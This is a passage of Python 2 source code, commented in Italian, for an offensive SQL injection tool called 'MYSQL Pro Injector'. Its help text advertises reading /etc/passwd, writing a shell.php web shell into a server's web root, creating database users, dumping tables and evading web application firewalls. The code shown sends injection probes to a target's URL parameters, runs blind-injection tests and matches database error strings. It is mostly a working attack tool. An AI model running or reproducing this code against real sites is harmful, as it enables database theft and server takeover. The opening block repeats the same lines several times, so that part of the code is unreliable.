            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"


####################################################
## SETTAGGIO COMANDI
####################################################

for arg in sys.argv:
   

   if arg == "-u" or arg == "--url":
        url = sys.argv[count+1]
   elif arg == "--metodo":
        metodo = sys.argv[count+1]
   elif arg == "--colmax":
        colmax = sys.argv[count+1]
   elif arg == "--param":
        param = sys.argv[count+1]
   elif arg == "--output":
        logfile = sys.argv[count+1]
   elif arg == "--proxy":
        proxy = sys.argv[count+1]
   elif arg == "--proxyauth":
        arg_proxy_auth = sys.argv[count+1]
   elif arg == "--dump":
        mode = arg;arg_dump = sys.argv[count]
   elif arg == "--full":
        mode = arg
   elif arg == "--schema":
        mode = arg;arg_schema = sys.argv[count]
   elif arg == "--dbs":
        mode = arg;arg_dbs = sys.argv[count]
   elif arg == "--fuzz":
        mode = arg;arg_fuzz = sys.argv[count]
   elif arg == "--info":
        mode = arg;arg_info = sys.argv[count]
   elif arg == "--string":
        arg_string = sys.argv[count+1]
   elif arg == "--test-blind":
        mode = arg;arg_tblind = sys.argv[count]
   elif arg == "--force-test":
        mode = arg;arg_ft = sys.argv[count]
   elif arg == "--test-all":
        mode = arg;arg_tall = sys.argv[count]
   elif arg == "--test-error":
        mode = arg;arg_error = sys.argv[count]
   elif arg == "--test-union":
        mode = arg;arg_union = sys.argv[count]
   elif arg == "--test-boolean":
        mode = arg;arg_boolean = sys.argv[count]
   elif arg == "--test-time":
        mode = arg;arg_time = sys.argv[count]
   elif arg == "--identify-waf":
        mode = arg;arg_waf = sys.argv[count]
   elif arg == "--cookie":
        arg_cookie = sys.argv[count+1]
   elif arg == "--ssl":
        arg_ssl = "on"
   elif arg == "-user":
        arg_umiht = sys.argv[count+1]
   elif arg == "-D":
        arg_database = sys.argv[count+1]
   elif arg == "-T":
        arg_table = sys.argv[count+1]
   elif arg == "-C":
        arg_columns = sys.argv[count+1]
   elif arg == "--start":
        num = int(sys.argv[count+1]) - 1
        table_num = num 
   elif arg == "-pwd":
        arg_pmiht = sys.argv[count+1]
   elif arg == "-d" or arg == "--debug":
        arg_debug = "on"
   elif arg == "--where":
        arg_where = sys.argv[count+1]
   elif arg == "--orderby":
        arg_orderby = sys.argv[count+1]
   elif arg == "--rowdisp":
        arg_rowdisp = sys.argv[count]
        arg_rowdisp = 0
   elif arg == "--evasion":
        arg_end = sys.argv[count+1]
        if arg_end == "#":
            arg_eva = "+"
        elif arg_end == "/*":
            arg_eva = "/**/"
        elif arg_end == "--":
            arg_eva = "+"
   count+=1



####################################################
##BANNER INFO INIZIALE
####################################################   
if len(sys.argv) <= 1:
   print '''       
      
            ___________________________________
           |                 |                 |
           |                 |                 |
           |                 |                 |
           |   ###     ###   |     ##    ##    |
           |   ## ## ## ##   |      ##  ##     |
           |   ##  ###  ##   |        ##       |
           |   ##       ##   |        ##       |
           |   ##       ##   |        ##       |         
           |                 |                 |
           |                 |                 |
           |                 |                 |                     
           |_________________|_________________|'''  
   print ' '
   print ' '
   print '[@] Multi Exploiter MySQL XMapper || MYSQL Pro Injector V=2.0 [@]'
   print ' '
   print '=================================================================================='
   print '=[#]Titolo:   MYSQL Pro Injector                                                 ='
   print '=[#]Versione:  2.0                                                               ='
   print '=[#]Autori:   Coded by FishXlab                                                  ='
   print '=[#]Data:     20/10/2018                                                         ='
   print '=[#]Linguaggio: Python                                                           ='
   print '=[#]Tested:   OS Parrot 3.x | Backbox 4.x | KaliLinux 1.0 | Windows 7,8,10       ='
   print '=[#]SE NOTATE QUALCHE ERRORE!!!!! SAPETE DOVE TROVARCI!!!!                       ='
   print '=================================================================================='
   print '>>>>>> --help PER LE OPZIONI <<<< == >>>> --version PER LE NUOVE VERSIONI  <<<<<<<'
   sys.exit(1)

print '\t========================================================='
print '\t=====| Stiamo Testando le tue impostazioni di Rete |====='
print '\t=========================================================\n\n'
try :
   IT = [(s.connect(('8.8.8.8', 80)), s.getsockname()[0], s.close()) for s in [socket.socket(socket.AF_INET, socket.SOCK_DGRAM)]][0][1]
   BLOCK = 'http://whatismyipaddress.com/ip/'+IT
   SITE = urllib2.urlopen(BLOCK)
   HTML = SITE.read()
   PAT = re.compile ('<img [^>]*src="([^"]+)')
   LIEN = PAT.findall(HTML)
   if 'http://cdn.whatismyipaddress.com/images/flags/it.png' in  LIEN :

     sys.exit(1)
   else :
     print '\t===================================================='
     print '\t==============| '+strftime("%d-%m-%Y %H:%M:%S", gmtime())+' |==============='
     print '\t===================================================='
     print '\t===========| [*] PROCESSO IN CORSO [*]  ============'
     print '\t===================================================='
     print '\n\n\n'
     time.sleep(2)

except urllib2.URLError:
    if mode == '--union' or mode == '--debug' or mode == '--blind' or mode == '--end' or mode == '--dump' or mode == '--full' or mode == '--info' or mode == '--dbs' or mode == '--schema' or mode == '--fuzz' or mode == '--string' :
	       print '\n\t[!] Il Comando Eseguito NON e Consentito OFFLINE !!'
	       print '\n\t[!] Assicurati di Essere Collegato ad una Rete.\n '



####################################################
## COMANDO NUOVE VERSIONI
####################################################
for arg in sys.argv:
        if arg == "--version":
           sys.exit(1)

			
####################################################
## COMANDO HELP
####################################################
for arg in sys.argv:
        if arg == "--help":
   
		   print '   -------------------------------'
		   print '  | ESEMPI PER UTILIZZARE IL TOOL |'
		   print '   -------------------------------'
		   print ' '
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1 --proxy 0.0.0.0:80 --test-blind'
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1 --ssl --cookies cook.txt --test-blind --test-inline'
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1+MIHT --proxy list_proxy.txt --full'
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1+MIHT --roles --proset --hex'
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1+MIHT --create-user --usr miht --pwd 1834'
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1+MIHT --file-create shell.php --file-dest=C:/var/www/'
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1+MIHT --file-read /etc/passwd'
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1+MIHT -D dbsito -T table -C col --dump --start 10'
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1+MIHT -D dbsito -T table -C col --dump --rowdisp '
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1+MIHT -D dbsito -T tbl_usr -C col --dump --orderby email'
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1+MIHT -D dbsito --fuzz-tbl=list_tables.txt'
		   print '  Esempio: miht.py -u www.sito.com/i.php?id=1+MIHT -D dbsito -T tbl_usr --fuzz-col="list_col.txt"'
		   print ' '
		   print ' >>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>'
		   print ' >> | MySQL Injection Options | >>'
		   print ' >>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>'
		   print '      '
		   print ' [#] Opzioni Target:'
		   print '------------------------------------------------------------------------------------'
		   print '      -u URL --url=URL     INSERIRE URL DEL TARGET.'
		   print '      --ssl                PER USARE UN INVIO DATI TRAMITE PROTOCOLLO SSL.'
		   print '      --proxy=PROXY        INSERIRE HTTP PROXY PER CONNETTERSI AL TARGET URL (p:80-8080).'
		   print '      --proxy=FILE         INSERIRE FILE CON PROXY LIST (p:80/8080).'
		   print '      '
		   print '      '
		   print ' [#] Opzioni Aggiuntive:'
		   print '------------------------------------------------------------------------------------'
		   print '      -d  --debug          PER AVERE LE QUERY INVIATE E RICEVUTE DAL TOOL.' 
		   print '      --cookies=FILE.TXT   PER USARE I FILE COOKIES di MOZILLA.'
		   print '      --output=FILE.TXT    SELEZIONARE IL FILE DOVE COPIARE I RISULTATI DEL TOOL.'
		   print '      '
		   print '      '
		   print ' [#] Tipologie Test MySQL Injection:'
		   print '------------------------------------------------------------------------------------'
		   print '      --test-blind         PER EFFETTUARE TEST METODO BLIND.'
		   print '      --string=STRINGA     INSERIRE UNA STRINGA PRESENTE NELLA PAGINA PER TEST BLIND.'
		   print '      '
		   print '      --force-test         PER FORZARE IL TEST A TUTTE LE TIPOLOGIE ANCHE IN CASO DI BLIND'
		   print '      --test-all           PER EFFETTUARE TUTTI I TEST SQLi.'
		   print '      --test-error         PER EFFETTUARE TEST SQLi Error Based.'
		   print '      --test-union         PER EFFETTUARE TEST SQLi Union Based.'
		   print '      --test-boolean       PER EFFETTUARE TEST SQLi Boolean Based.'
		   print '      --time-time          PER EFFETTUARE TEST SQLi Time Based.'
		   print '      --test-inline        PER EFFETTUARE TEST SQLi Inline Queries.'
		   print '      --test-stacked       PER EFFETTUARE TEST SQLi Stacked Queries.'
		   print '      '
		   print '      '
		   print ' [#] Opzioni Iniezzione/Estrazione Dati:'
		   print '------------------------------------------------------------------------------------'
		   print '      --file-write=FILE    INSERIRE NOME FILE DA INIETTARE TRAMITE DB DENTRO IL SERVER.'
		   print '      --file-dest=DIR      INSERIRE LA DESTINAZIONE DIRECTORY DOVE SALVARE IL FILE.'
		   print '      --file-read=FILE     INSERIRE IL NOME DEL FILE DA LEGGERE TRAMITE DB DAL SERVER'
		   print '      --create-user        PER CREARE UN UTENTE NUOVO NEL DATABASE, usare --usr e --pwd.'
		   print '      --sql-query=QUERY    INSERIRE UNA QUERY DA ESEGUIRE NEL TARGET.'
		   print '      --full               PER ESTRARRE TUTTO: INFO, DATABASE, TAVOLE, COLONNE, DATI.'
		   print '      --roles              PER ESTRARRE INFORMAZIONI PRIVILEGI, USERS E PASSWORD.    '
		   print '      --info               PER ESTRARRE LE INFORMAZIONI DEL DATABASE.    '
		   print '      --dbs                PER ESTRARRE TUTTI I DATABASE DEL SERVER.          '
		   print '      --tables             PER AVERE LE TABELLE DEL DATABASE.'
		   print '      --columns            PER AVERE LE COLONNE DELLA TABELLA.'
		   print '      -D DB                INSERIRE NOME DEL DATABASE DA CUI ESTRARRE.'
		   print '      -T TBL               INSERIRE LA TABELLA DA CUI ESTRARRE. '
		   print '      -C COL               INSERIRE LA COLONNA DA CUI ESTRARRE.'
		   print '      '
		   print '      '
		   print ' [#] Ottimizzazione Iniezzione/Estrazione:'
		   print '------------------------------------------------------------------------------------'
		   print '      --dump               PER VISUALIZZARE I DATI DA ESTRARRE.'
		   print '      --rowdisp            PER NON VISUALIZZARE LE ROW QUANDO LE ESTRAI.'
		   print '      --orderby=COL        PER UTILIZZARE LA CLAUSOLA "ORDER BY" QUANDO ESTRAI DATI.'
		   print '      --where=COL,VALUE    PER UTILIZZARE LA CLAUSOLA "WHERE" QUANDO ESTRAI DATI.'
		   print '      --start=ROW          INSERIRE NUMERO DI ROW DA ESTRARRE.'
		   print '      --fuzz-tbl           PER TROVARE TABELLE E COLONNE CON UNA WORDLIST.  '
		   print '      --fuzz-col           PER TROVARE TABELLE E COLONNE CON UNA WORDLIST.  '
		   print '      --evasion            PER USARE /**/ E /* inserisci --evasion /*, default(+,#) '
		   print '      --proset             PER USARE (MID((IFNULL(CAST(QUERY AS CHAR))),1,50)). '
		   print '      --usr=NAME           INSERIRE NOME UTENTE DA CREARE NEL DB. '
		   print '      --pwd=PASSWORD       INSERIRE PASSWORD UTENTE DA CREARE NEL DB. '
		   print '      '
		   print '      '
		   print ' ========================================================================='
		   print ' == Tutti i risultati verranno salvati in '+logfile+' . Buon Lavoro     =='
		   print ' ========================================================================='
		   sys.exit(1)




###################
## APRO LOG FILE
##################
file = open(logfile, "a")


####################################################
## CONDIZIONI ALLOW E DENY :D
####################################################
if "'" in url:
        print "[-] Risulta esserci un'apice"
        sys.exit(1)

if mode == "None":
        print "[-] Opzione non esistente!\n[-] Bisogno di Aiuto? --help\n"
        sys.exit(1)

if mode == "--create-user" and arg_usr == "None" and arg_pwd == "None":
        print "[-] Devi Includere --usr (nome utente) e --pwd (password) ![-]"
        sys.exit(1)

if mode == "--test-all":
        if mode == "--test-blind" or  mode == "--test-error" or mode == "--test-union" or mode == "--test-boolean" or mode == "--test-time" or mode == "--test-inline" or mode == "--test-stacked" or mode == "--force-test":
                print "[-] Non puoi usare '--test-all' e specificare quale test eseguire, usa '--test-all' senza altri test ![-]"
                sys.exit(1)

if mode == "--force-test": 
        if mode == "--test-error" or mode == "--test-union" or mode == "--test-boolean" or mode == "--test-time" or mode == "--test-inline" or mode == "--test-stacked":
                print "[-] Per forzare l'esecuzione di tutti i test non serve specificare quale test usare, usa --force-test senza altri test ![-]"
                sys.exit(1)

if arg_columns != "None":
        arg_columns = arg_columns.split(",")
if arg_insert != "None":
        arg_insert = arg_insert.split(",")

if mode == "--tables" and arg_database == "None":
        print "[-] Devi Includere -D !\n[-] Bisogno di Aiuto? --help\n"
        sys.exit(1)


if mode == "--dump":
        if arg_table == "None" or arg_columns == "None":
                print "[-] Devi includere -T e -C , -D  opzionale\n[-] Bisogno di Aiuto? --help\n"
                sys.exit(1)

if proxy != "None":
        if len(proxy.split(".")) == 2:
                proxy = open(proxy, "r").read()
        if proxy.endswith("\n"):
                proxy = proxy.rstrip("\n")
        proxy = proxy.split("\n")

if url[:4] != "http": 
   url = "http://"+url


if arg_ssl == "off":
        if url[:4] != "http": 
                url = "http://"+url
else:
        if url[:5] != "https":
                url = "https://"+url
if url.endswith("/*"):
	url = url.rstrip('/*')
if url.endswith("#"):
	url = url.rstrip('#')
if arg_cookie != "None":
        try:
                cj = cookielib.MozillaCookieJar()
                cj.load(arg_cookie)
                cookie_handler = urllib2.HTTPCookieProcessor(cj)
        except:
                print "[!] Si e verificato un problema durante il caricamento del file dei cookies!"
                print "[!] Assicurarsi che il file dei cookies sia in formato Mozzilla Cookie File"
                print "[!] http://xiix.wordpress.com/2006/03/23/mozillafirefox-cookie-format/\n"
                sys.exit(1)
else:
        cookie_handler = urllib2.HTTPCookieProcessor()

        
####################################################
## BANNER DI AVVIO COMANDO
####################################################


site = urlparse.urlsplit(url)[1].split(':')[0]


ip = socket.gethostbyname(site) 


path = urlparse.urlparse(url).path

parsed = urlparse.urlparse(url)
params = urlparse.parse_qsl(parsed.query)
print "============================================"
print "[+] Avvio >> ",strftime("%H:%M:%S", gmtime())
print "============================================"
print "[*] URL:",url;file.write("\n\n[*] URL: "+url)
print "[*] IP:",ip;file.write("\n\n[*] IP: "+ip)
print "[*] SITO:",site;file.write("\n\n[*] SITO: "+site)
print "[*] PERCORSO:",path;file.write("\n\n[*] PAGINA: "+path)
for x,y in params:
  if params == 1:
    print "[*] PARAMETRO:"+x;file.write("\n\n[*+] PARAMETRI: "+x)
  else:
    ak = "[*] PARAMETRI:"+x;file.write("\n\n[*+] PARAMETRI: "+x)
    print ak
print "[*] METODO:",metodo;file.write("\n\n[*] METODO: "+metodo)
print "[*] EVASION:",arg_eva,arg_end;file.write("\n[*] EVASION: "+arg_eva+" "+arg_end) 
if url[:5] == "https":
        print "[+] SSL: Si";file.write("\n[+] SSL: Si")
else:
        print "[-] SSL: No";file.write("\n[-] SSL: No")
if arg_cookie == "None": 
        print "[*] COOKIES: No";file.write("\n[*] COOKIES: No")
else:
        print "[*] COOKIES: Si";file.write("\n[*] COOKIES: Si")
proxy_list = [];proxy_list_count = []
if proxy != "None":
    print "[*] Connessione al proxy...";file.write("\n[+] Connessione al proxy...")
    for p in proxy:
        
        try:
                match = re.findall(":",p)
                if len(match) == 3:
                    arg_proxy_auth = []
                    prox = p.split(":")
                    arg_proxy_auth += prox
                if arg_proxy_auth != "":
                    proxy_auth_handler = urllib2.HTTPBasicAuthHandler()
                    proxy_auth_handler.add_password("none",p,arg_proxy_auth[2],arg_proxy_auth[3])
                    opener = urllib2.build_opener(proxy_auth_handler)
                    opener.open("http://www.google.com")
                    proxy_list.append(urllib2.build_opener(proxy_auth_handler, cookie_handler))
                    proxy_list_count.append(p);arg_proxy_auth = ""
                else:
                    proxy_handler = urllib2.ProxyHandler({'http': 'http://'+p+'/'})
                    opener = urllib2.build_opener(proxy_handler)
                    opener.open("http://www.google.com")
                    proxy_list.append(urllib2.build_opener(proxy_handler, cookie_handler))
                    proxy_list_count.append(p)
                if len(match) == 3 or len(match) == 1:
                    print "\t[+] PROXY:",p,"- Connessi con Successo";file.write("\n\t[+] PROXY:"+p+" - Connessi con Successo")
                else:
                    print "\t[+] PROXY:",p,arg_proxy_auth[2]+":"+arg_proxy_auth[3]+"- Successo";file.write("\n\t[+] PROXY:"+p+" - Successo")
        except:
            print "\t[-] PROXY:",p,"- Connessione Fallita [ERRORE]:",sys.exc_info()[0];file.write("\n\t[-] PROXY:"+p+" -Connessione Fallita [ERROR]: "+str(sys.exc_info()[0]))
            pass
    if len(proxy_list) == 0:
        print "[-] PROXY: Connessione Al Proxy Fallita"
        print "\n============================================" 
        print "[-] Chiusura: %s" % time.strftime("%X");file.write("\n[#] %s" % time.strftime("%X")) 
        print "============================================" 
        sys.exit(1) 
    print "[+] PROXY: Si";file.write("\n[+] Proxy: Si")
else:
	print "[-] PROXY: No";file.write("\n[+] Proxy: No")
	proxy_list.append(urllib2.build_opener(cookie_handler))

	proxy_list_count.append("None")
proxy_num = 0
proxy_len = len(proxy_list)
print "[*] AGENT:",agent;file.write("\n[+] Agent: "+agent)
       
time.sleep(4)

####################################################
## VERIFICA QUANTITà PARAMETRI INIETTABILI
####################################################
print "\n============================================"
print "==|    Verifica Parametri Iniettabili    |=="
print "============================================"

##SETTAGGIO VARIABILI

parsed = urlparse.urlparse(url)
head_url = url
queryz = parsed.query
queryz = queryz.split("&")
parameter = queryz
maxim = len(parameter)

##SE I PARAMETRI SONO MAGGIORI DI 1
if len(parameter) >= 1:
  ##CICLO PER TESTARE UNO A UNO I PARAMETRI
 i = 0
 while i < maxim:
   a = parameter[i] 
   i = i + 1
   head_url = "http://"+site+path+"?"+a
   connection = urllib.urlopen(head_url)
   response = connection.getcode()
   inj = "%27" ## '
   read1 = inviodati(head_url,inj)
   inj = "%28" ## (
   read2 = inviodati(head_url,inj)
   inj = "%29" ## )
   read3 = inviodati(head_url,inj)
   inj = "%2F" ## /
   read4 = inviodati(head_url,inj)
   inj = "%22" ## "
   read5 = inviodati(head_url,inj)
   inj = "%5C" ## \
   read6 = inviodati(head_url,inj)
   inj = "%3C" ## <
   read7 = inviodati(head_url,inj)
   inj = "%3E" ## >
   read9 = inviodati(head_url,inj)
   inj = "%23" ## #
   read10 = inviodati(head_url,inj)
   inj = "%40" ## @
   read11 = inviodati(head_url,inj)
   inj = "%5E" ## ^
   read12 = inviodati(head_url,inj)
   inj = "%7C" ## |
   read13 = inviodati(head_url,inj)
   inj = "%21" ## !
   read14 = inviodati(head_url,inj)
   inj = "%2A" ## *
   read15 = inviodati(head_url,inj)
   az = urllib2.urlopen(head_url)
   azurl = az.read()
## 1 TEST PARAMETRO
   if azurl != read1 or azurl != read2 or azurl != read3 or azurl != read4 or azurl != read5 or azurl != read6 or azurl != read7  or azurl != read9 or azurl != read10 or azurl != read11 or azurl != read12 or azurl != read13 or azurl != read14 or azurl != read15 and response == 200:
     ini = 1
     p_in = a
     head_url = "http://"+site+path+"?"+p_in
     inj = "%27%3C%22%27%3E%29%25%28"
     readm1 = inviodati(head_url,inj)
     inj = "%22%22%28%22%27%2C%28%28%22%2C%29%27"
     readm2 = inviodati(head_url,inj)
     inj = "%2F%2Anull%2A%2F%23%23"
     readm3  = inviodati(head_url,inj)
     inj = "%27%3E%3C%27%27%3E"
     readm4  = inviodati(head_url,inj)
     inj = "%22%3E%3C%22%22%3E "
     readm5  = inviodati(head_url,inj)
     inj = "%2F%2A%2A%2F%20-%20%2F%2A1%3D2%2A%2F--"
     readm6  = inviodati(head_url,inj)
     inj = "%7C%7C%20%40null%20%7C%7C%20%2Anull"
     readm7  = inviodati(head_url,inj)
     inj = "%27%20and%20%271%27%3D%272%27"
     readm8  = inviodati(head_url,inj)
     ## 1a TEST PARAMETRO, SE VULNERABILE A %27 CONTINUA E APPROFONDISCE
     if azurl != readm1 or azurl != readm2 or azurl != readm3 or azurl != readm4 or azurl != readm5 or azurl != readm6 or azurl != readm7 or azurl != readm8 and response == 200:
        time.sleep(0.5)
        print "[+] Il Parametro  '",p_in,"' risulta iniettabile [+]"
        print "--------------------------------------------------------------------------------------------------"
        time.sleep(1)
     ## 1b TEST PARAMETRO, SE L'APPROFONDIMENTO NON RISULTA POSITIVO ESCE
     elif azurl == readm1 or azurl == readm2 or azurl == readm3 or azurl == readm4 or azurl == readm5 or azurl == readm6 or azurl == readm7 or azurl == readm8 or response == 404:
          time.sleep(0.5)
          print "[-] Siamo Spiacenti ma il parametro non risulta vulnerabile [-]"
          print "[-] La pagina potrebbe non contenere collegamenti ad un database o non eseguire nessuna query [-]"   
          print "[!] Anche possibile che i parametri GET o POST siano protetti da iniezioni esterne [!]"
          print "--------------------------------------------------------------------------------------------------"
          time.sleep(1)
     ## 1C TEST PARAMETRO, SE LA PAGINA RESTITUISCE 503 O BLOCCA RICHIESTA APPROFONDIMENTO WAF
     elif azurl != readm1 or azurl != readm2 or azurl != readm3 or azurl != readm4 or azurl != readm5 or azurl != readm6 or azurl != readm7 or azurl != readm8 and response == 403 or response == 406 or response == 500 or response == 501 or response == 502 or response == 503 :
        time.sleep(0.5)
        waf_url
        print "[!] Possibile che sia presente un WAF nel server [!]"
        time.sleep(2)
        ## SE NELLA PAGINA RISULTANO IDENTIFICATE PROTEZIONI RICERCA UN ANTI FIREWALL
        print "[*] Vuoi che proviamo a identificare WAF, IPS, IDS? " 
        waff = raw_input("[#] Digita YES per identificare o NO per continuare: ")
        if waff == "YES" or waff == "Yes" or waff == "yes" or waff == "Y" or waff == "y":
             waf_id_by(head_url,a)
        elif waff == "NO" or waff == "no" or waff == "No" or waff == "n" or waff == "N":
             print "acc"
   ## SE IL PARAMETRO NON è VULNERABILE 
   elif azurl == read2 or azurl == read3 or azurl == read4 or azurl == read5 or azurl == read6 or azurl == read7 or azurl == read9 or azurl == read10 or azurl == read11 or azurl == read12 or azurl == read13 or azurl == read14 or azurl == read15 or response == 404:
     time.sleep(0.5)
     p_nn = a
     print "[-] Siamo Spiacenti ma il parametro  '",p_nn,"' non risulta vulnerabile [-]"
     print "[-] La pagina potrebbe non contenere collegamenti ad un database o non eseguire nessuna query [-]"   
     print "[!] Anche possibile che i parametri GET o POST siano protetti da iniezioni esterne [!]"
     print "--------------------------------------------------------------------------------------------------"
     time.sleep(1)
   elif mode == "--identify-waf" or azurl != readm1 or azurl != readm2 or azurl != readm3 or azurl != readm4 or azurl != readm5 or azurl != readm6 or azurl != readm7 or azurl != readm8 and response == 403 or response == 406 or response == 500 or response == 501 or response == 502 or response == 503: 
     time.sleep(0.5)
     print "[!] Possibile che sia presente un WAF nel server [!]"
     time.sleep(2)
     ##SE NELLA PAGINA RISULTANO IDENTIFICATE PROTEZIONI RICERCA UN ANTI FIREWALL
     print "[*] Vuoi che proviamo a identificare WAF, IPS, IDS? " 
     waff = raw_input("[#] Digita YES per identificare o NO per continuare: ")
     if waff == "YES" or waff == "Yes" or waff == "yes" or waff == "Y" or waff == "y":
         waf_id_by(head_url,a)
     elif waff == "NO" or waff == "no" or waff == "No" or waff == "n" or waff == "N":
         print "acc"
   else:
     print "[*] Attendere.... [*]"
     time.sleep(4.0)
     sys.exit(1)


   
####################################################
## TIPOLOGIA BLINd MYSQL INJECTION
####################################################
if mode == "--test-blind" or mode == "--test-all" or mode == "--test-error" or mode == "--test-union" or mode == "--test-stacked" or mode == "--test-inline" or mode == "--test-boolean" or mode == "--test-time" and blind_sess == '' and mt_bl == '':
    rr = urllib2.urlopen(head_url)
    error = rr.read()
    print "\n============================================"
    print "==| Verifica Parametro metodologia Blind |=="
    print "============================================"
    print p_in
    if 'mysql_fetch_assoc()' in error or 'mysql_num_rows' in error or 'mysql_fetch_array()' in error or 'You have an error in your SQL syntax' in error or 'MariaDB server version for the right syntax' in error or 'Warning: mysql_' in error or 'function.mysql' in error or 'MySQL result index' in error or 'MySQL' in error or 'MySQL Error' in error or 'MySQL ODBC' in error or 'MySQL Driver' in error or 'mysqli.query' in error or 'num_rows' in error or 'mysql error:' in error or 'supplied argument is not a valid MySQL result resource' in error or 'on MySQL result index' in error or 'Error Executing Database Query' in error or 'mysql_' in error or 'Microsoft JET Database' in error or 'ADODB.Recordset' in error or 'Microsoft OLE DB Provider' in error or 'Unclosed quotes' in error or 'ADODB.Command' in error or 'ADODB.Field error' in error or 'Microsoft VBScript' in error or 'Microsoft OLE DB Provider for SQL Server' in error or 'Unclosed quotation mark' in error or 'Microsoft OLE DB Provider for Oracle' in error or 'Active Server Pages error' in error or 'OLE/DB provider returned message' in error or 'OLE DB Provider for ODBC' in error or '800a0d5d' in error or '800a000d' in error or 'Unclosed quotation mark after the character string' in error or '[Microsoft][SQL Server Native Client 11.0][SQL Server]' in error or 'Warning: odbc_' in error or 'ORA-00921: unexpected end of SQL command' in error or 'ORA-01756' in error or 'ORA-' in error or 'Oracle ODBC' in error or 'Oracle Error' in error or 'Oracle Driver' in error or 'Oracle DB2' in error or 'error ORA-' in error or 'SQL command not properly ended' in error  or 'DB2 ODBC' in error or 'DB2 error' in error or 'DB2 Driver' in error or 'ODBC SQL' in error or 'ODBC DB2' in error or 'ODBC Driver' in error or 'ODBC Error' in error or 'ODBC Microsoft Access' in error or 'ODBC Oracle' in error or 'ODBC Microsoft Access Driver' in error or 'Warning: pg_' in error or 'PostgreSql Error:' in error or 'function.pg' in error or 'Supplied argument is not a valid PostgreSQL result' in error or 'PostgreSQL query failed: ERROR: parser: parse error' in error or 'pg_' in error or 'Warning: sybase_' in error or 'function.sybase' in error or 'Sybase result index' in error or 'Sybase Error:' in error or 'Sybase: Server message:' in error or 'sybase_' in error or '[Sybase][ODBC Driver]:' in error or 'java.sql.SQLSyntaxErrorException: ORA-' in error or 'org.springframework.jdbc.BadSqlGrammarException:' in error or 'javax.servlet.ServletException:' in error or 'java.lang.NullPointerException' in error or 'Error Executing Database Query' in error or 'SQLServer JDBC Driver' in error or 'JDBC SQL' in error or 'JDBC Oracle' in error or 'JDBC MySQL' in error or 'JDBC error' in error or 'JDBC Driver' in error or 'java.io.IOException: InfinityDB' in error or 'Warning: include' in error or 'Fatal error: include' in error or 'Warning: require' in error or 'Fatal error: require' in error or 'ADODB_Exception' in error or 'Warning: include(' in error or 'Warning: require_once(' in error or 'function.include' in error or 'Disallowed Parent Path' in error or 'function.require' in error or 'Warning: main(' in error or 'Warning: session_start()' in error or 'Warning: getimagesize()' in error or 'Warning: array_merge()' in error or 'Warning: preg_match()' in error or 'GetArray()' in error or 'FetchRow()' in error or 'Warning: preg_' in error or 'Warning: ociexecute()' in error or 'Warning: ocifetchstatement()' in error or 'PHP Warning:' in error or 'Version Information: Microsoft .NET Framework' in error or 'ASP.NET is configured to show verbose error messages' in error or 'BOF or EOF' in error or 'Unclosed quotation mark' in error or 'Error converting data type varchar to numeric' in error and response == 200:				
     print "[+] Il Parametro restituisce l'errore output del dbms, SQL Injection Blind NON necessaria. [+]\n\n\n"
     blind_sess = "no"
     mt_bl = "off"
    else:   
     print "[!] Il Parametro NON restituisce l'errore output del dbms [!]";file.write("\n[!] Il Parametro NON restituisce l'errore output del dbms [!]")
     print "[!] Possibile che sia necessaria la Metodologia Blind nell'SQL Injection [!]"
     time.sleep(0.5)
     print "[!] Eseguiremo un Test per definire se e possibile usare la metodologia Blind [!]" 
     print "[*] Test in corso.... [*]"
     inj = arg_eva+"AND"+arg_eva+"1=1"+arg_end
     read7 = inviodati(head_url,inj)
     time.sleep(1)
     inj = arg_eva+"AND"+arg_eva+"1=2"+arg_end
     read7 = inviodati(head_url,inj)
     time.sleep(1)
     if bt_uno_pri != bt_uno_sec or bt_due_pri != bt_due_sec or bt_tre_pri != bt_tre_sec or bt_quattro_pri != bt_quattro_sec or bt_cinque_pri != bt_cinque_sec or bt_sei_pri != bt_sei_sec:
      if mode == "--string-blind" and string_blind != '':
        head_url = url
        source = inviodati(head_url,inj)
        match = re.findall(arg_string,source)
        if len(match) == 1 and response == 200:
          print "[+] SQL Injection Blind CONFERMATA ! [+]"
          print "[+] La metodologia Blind e assolutamente necessaria per stabilire la risposta del dbms in caso non ci sia un errore outuput [+]";file.write("\n[+] La metodologia Blind e assolutamente necessaria per stabilire la risposta del dbms in caso non ci sia un errore outuput [+]")
          print "[!] !!! ATTENZIONE !!! CON LA METODOLOGIA BLIND E POSSIBILE USARE SOLO LE TIPOLOGIE: Time-Based, Boolean-Based e Stacked-Queries, SE VUOI COMUNQUE ESEGUIRE TUTTI I TEST ALLORA USA IL COMANDO --force-test [!]\n"
          print "[!] !!! ATTENZIONE !!! Il tool dopo il Blind Test memorizza in automatico se Necessaria o no la metodologia, quindi modifica automaticamente le query in base al risultato [!]\n\n\n"
          blind_sess = yes
          mt_bl = on
        elif len(match) > 1 and response == 200:
          print "[-] SQL Injection Blind NON SUPPORTATA ! [-]"
